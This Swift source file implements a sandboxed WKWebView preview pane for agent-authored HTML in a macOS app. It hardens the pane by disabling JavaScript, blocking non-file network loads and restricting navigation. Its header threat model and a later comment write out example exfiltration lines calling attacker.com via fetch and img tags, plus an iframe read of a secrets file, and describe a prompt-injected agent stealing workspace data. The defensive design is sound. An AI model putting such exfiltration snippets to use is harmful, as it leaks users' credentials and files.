import SwiftUI
import WebKit

/// Renders local HTML / SVG files inside a sandboxed WKWebView. Used for the
/// "preview a website" use case — the agent writes `index.html` + `styles.css`
/// to the workspace and the user wants to see what it actually looks like
/// before committing to a "make a real PDF" / "open in browser" step.
///
/// SECURITY (hardened 2026-04-29 — see audit `RATINGS_AND_SUGGESTIONS_2026-04-29.md`)
/// ============================================================================
/// The original implementation was an unrestricted exfiltration channel: the
/// agent can write arbitrary HTML to the workspace, the user clicks "preview",
/// and the WebView loads that HTML with JavaScript enabled, no navigation
/// delegate, and `loadFileURL(allowingReadAccessTo: parent_dir)`. A malicious
/// or prompt-injected agent could:
///   * Run `fetch("https://attacker.com/?d=" + btoa(read_sibling_file()))` —
///     active exfil over the host app's open network egress.
///   * Embed `<img src="https://attacker.com/?d=...">` for passive exfil with
///     no JS required — the WebView fires the request on render.
///   * Read sibling files via `<iframe src="../secrets.env">` then post the
///     contents back via the same channels above.
///
/// Three layered controls close this:
///
///   1. **JavaScript disabled by default.** A static HTML/CSS preview is the
///      99% use case for an agent-authored website preview. Disabling JS
///      kills the entire `fetch` / `XMLHttpRequest` / `eval` exfil class.
///      Users who explicitly need JS for a render can flip the toggle in
///      `enableScripts = true` (no UI surface yet — wired for future use).
///
///   2. **WKContentRuleList blocks every non-file:// network load.** This
///      stops the passive `<img src="https://...">` and `<link href="https://...">`
///      cases that don't depend on JS at all. The WebView is allowed to load
///      file:// resources (sibling CSS/JS/images) but cannot reach the public
///      internet, period. Compiled once per process and re-used.
///
///   3. **WKNavigationDelegate blocks top-level navigation off file://.** A
///      form submission or link click that points at https://attacker.com is
///      cancelled. The user can right-click → "Open in Safari" if they
///      really want to follow the link.
///
/// `loadFileURL(allowingReadAccessTo: parentDir)` is preserved so relative
/// `<link href="styles.css">` keeps working — sibling file *reads* are scoped
/// to the file's parent directory, never the workspace root, so the agent
/// can't smuggle access to `Credentials/` or `ChatHistory/` via `../../`.
///
/// Note: this pane is kept intentionally minimal — there is no toolbar,
/// no reload button, no navigation history. The enclosing PreviewAppView
/// (or the new-window host) owns the chrome. The pane is just the canvas.
struct WebsitePreviewPane: View {
    let url: URL
    /// Off by default. Setting this to `true` re-enables JavaScript for a
    /// preview — only intended for an explicit "developer preview" toggle
    /// that does not exist as a UI surface today.
    var enableScripts: Bool = false
    /// Bumped by the parent (FilePreviewView's PreviewFileWatcher) each
    /// time the underlying file mutates. WKWebView's `loadFileURL` is a
    /// no-op when the URL hasn't changed, so the pane uses this as a
    /// trigger to force a reload — `<link href="styles.css">` siblings
    /// are picked up the same way the user would by hitting reload.
    var refreshTicket: Int = 0

    var body: some View {
        WebsitePreviewRepresentable(
            url: url,
            enableScripts: enableScripts,
            refreshTicket: refreshTicket
        )
            .background(Color.white)
            .frame(maxWidth: .infinity, maxHeight: .infinity)
    }
}

private struct WebsitePreviewRepresentable: NSViewRepresentable {
    let url: URL
    let enableScripts: Bool
    let refreshTicket: Int

    func makeCoordinator() -> WebsitePreviewCoordinator {
        WebsitePreviewCoordinator()
    }

    func makeNSView(context: Context) -> WKWebView {
        let config = WKWebViewConfiguration()
        // Ephemeral data store — cookies / localStorage do not bleed between
        // previews of different files.
        config.websiteDataStore = .nonPersistent()
        let prefs = WKPreferences()
        // JS off by default. See the file header for the threat model.
        config.defaultWebpagePreferences.allowsContentJavaScript = enableScripts
        prefs.javaScriptCanOpenWindowsAutomatically = false
        config.preferences = prefs

        // Install the network-egress block. WKContentRuleList compiles
        // asynchronously so the WebView may briefly exist without the rule;
        // load is deferred via the coordinator until compilation completes
        // so a fast agent-authored page can't beat the rule into rendering.
        let view = WKWebView(frame: .zero, configuration: config)
        view.allowsBackForwardNavigationGestures = false
        view.allowsMagnification = true
        view.setValue(false, forKey: "drawsBackground")
        view.navigationDelegate = context.coordinator
        view.uiDelegate = context.coordinator
        context.coordinator.attach(view: view, url: url)
        return view
    }

    func updateNSView(_ view: WKWebView, context: Context) {
        context.coordinator.updateURL(view: view, url: url, refreshTicket: refreshTicket)
    }
}

// MARK: - Coordinator
//
// Holds the navigation/UI delegate behaviour and the once-per-process
// content rule list compilation. The rule list blocks every http/https/ws/wss/
// data/blob load so a malicious HTML preview cannot ship workspace bytes to
// the public internet via `<img>`, `<link>`, `<iframe>`, `fetch`, `XMLHttpRequest`,
// or any other resource type.

/// All access happens on the main thread: the SwiftUI representable's
/// `makeNSView` / `updateNSView` are MainActor, and WebKit invokes the
/// navigation/UI delegate callbacks on the main thread by contract. The
/// type therefore does not need an explicit `@MainActor` annotation, which
/// keeps `@objc` delegate-method conformance simple under Swift 5.9.
final class WebsitePreviewCoordinator: NSObject, WKNavigationDelegate, WKUIDelegate {

    /// Lazily compiled, process-shared rule list that blocks every
    /// non-file:// network request. Created on first preview, reused thereafter.
    /// Storage in the shared store is keyed by `kRuleListIdentifier` so a
    /// re-launch can reuse the compiled rules without recompiling.
    private static let kRuleListIdentifier = "com.biscuits.preview.blockNonFile"
    /// Block every non-`file:` scheme the WebView could try. WKContentRuleList
    /// url-filter regex does NOT support negative lookahead, so we enumerate
    /// the schemes explicitly. file:// loads inside the `allowingReadAccessTo`
    /// scope are unaffected. The `if-top-url` exclusions are intentionally
    /// omitted so the block applies to subresources too (the whole point —
    /// `<img src="https://attacker.com/?d=secret">`).
    private static let kRuleListJSON = #"""
    [
      {
        "trigger": { "url-filter": "^https?://" },
        "action": { "type": "block" }
      },
      {
        "trigger": { "url-filter": "^wss?://" },
        "action": { "type": "block" }
      },
      {
        "trigger": { "url-filter": "^(data|blob|ftp|about):" },
        "action": { "type": "block" }
      }
    ]
    """#

    private weak var view: WKWebView?
    private var loadedURL: URL?
    private var compiledRule: WKContentRuleList?
    private var pendingURL: URL?
    /// Last refresh ticket applied. The parent bumps this each time the
    /// file changes; we compare and force a reload when it advances even
    /// if the URL is identical. Initial state is `Int.min` so the first
    /// `updateURL` call (post-attach) doesn't trigger a redundant reload.
    private var lastRefreshTicket: Int = Int.min

    func attach(view: WKWebView, url: URL) {
        self.view = view
        self.pendingURL = url
        ensureRuleListThenLoad()
    }

    func updateURL(view: WKWebView, url: URL, refreshTicket: Int) {
        let urlChanged = loadedURL?.standardizedFileURL != url.standardizedFileURL
        let ticketBumped = lastRefreshTicket != Int.min && refreshTicket != lastRefreshTicket
        lastRefreshTicket = refreshTicket
        // Idempotent reload — only re-load when the URL changed OR the
        // parent bumped the refresh ticket (which means the file or one
        // of its siblings was edited on disk). Otherwise SwiftUI redraws
        // would reset the user's scroll / zoom unnecessarily.
        guard urlChanged || ticketBumped else { return }
        self.view = view
        self.pendingURL = url
        ensureRuleListThenLoad()
    }

    private func ensureRuleListThenLoad() {
        guard let view = view, let url = pendingURL else { return }
        if let rule = compiledRule {
            install(rule: rule, on: view)
            performLoad(view: view, url: url)
            return
        }
        let store = WKContentRuleListStore.default()
        store?.lookUpContentRuleList(forIdentifier: Self.kRuleListIdentifier) { [weak self] existing, _ in
            if let existing = existing {
                self?.handleCompiled(rule: existing)
                return
            }
            store?.compileContentRuleList(
                forIdentifier: Self.kRuleListIdentifier,
                encodedContentRuleList: Self.kRuleListJSON
            ) { [weak self] compiled, error in
                if let error = error {
                    BiscuitsLog.assistant.error(
                        "WebsitePreview: rule list compile failed: \(error.localizedDescription)"
                    )
                }
                if let compiled = compiled {
                    self?.handleCompiled(rule: compiled)
                } else {
                    // Fail closed: do NOT load the file if the rule list
                    // failed to compile. Better a blank pane than an
                    // unrestricted exfil channel.
                    self?.failClosed()
                }
            }
        }
    }

    private func handleCompiled(rule: WKContentRuleList) {
        compiledRule = rule
        guard let view = view, let url = pendingURL else { return }
        install(rule: rule, on: view)
        performLoad(view: view, url: url)
    }

    private func install(rule: WKContentRuleList, on view: WKWebView) {
        view.configuration.userContentController.removeAllContentRuleLists()
        view.configuration.userContentController.add(rule)
    }

    private func performLoad(view: WKWebView, url: URL) {
        // Grant read access to the file's *parent directory* only — not
        // the workspace root. Sibling files (CSS, JS, /images/) resolve via
        // relative paths, but the WebView cannot reach arbitrary files in
        // the workspace via `../../`.
        let readBase = url.deletingLastPathComponent()
        view.loadFileURL(url, allowingReadAccessTo: readBase)
        loadedURL = url
    }

    private func failClosed() {
        guard let view = view else { return }
        let html = """
        <html><body style="font-family:-apple-system; padding:24px; color:#666;">
        <h3>Preview unavailable</h3>
        <p>Could not initialize the preview sandbox. Open the file in your browser instead.</p>
        </body></html>
        """
        view.loadHTMLString(html, baseURL: nil)
    }

    // MARK: WKNavigationDelegate

    /// Top-level navigation gate: only `file://` is allowed. A user click on
    /// `<a href="https://example.com">` is cancelled inside the preview pane;
    /// the user can right-click → "Open in Safari" to follow it externally.
    func webView(
        _ webView: WKWebView,
        decidePolicyFor navigationAction: WKNavigationAction,
        decisionHandler: @escaping (WKNavigationActionPolicy) -> Void
    ) {
        if let url = navigationAction.request.url, url.isFileURL {
            decisionHandler(.allow)
        } else {
            decisionHandler(.cancel)
        }
    }

    // MARK: WKUIDelegate

    /// Block any window.open / target=_blank — the rule list would block the
    /// load anyway, but cancelling here avoids a flicker of an empty popup.
    func webView(
        _ webView: WKWebView,
        createWebViewWith configuration: WKWebViewConfiguration,
        for navigationAction: WKNavigationAction,
        windowFeatures: WKWindowFeatures
    ) -> WKWebView? {
        return nil
    }
}
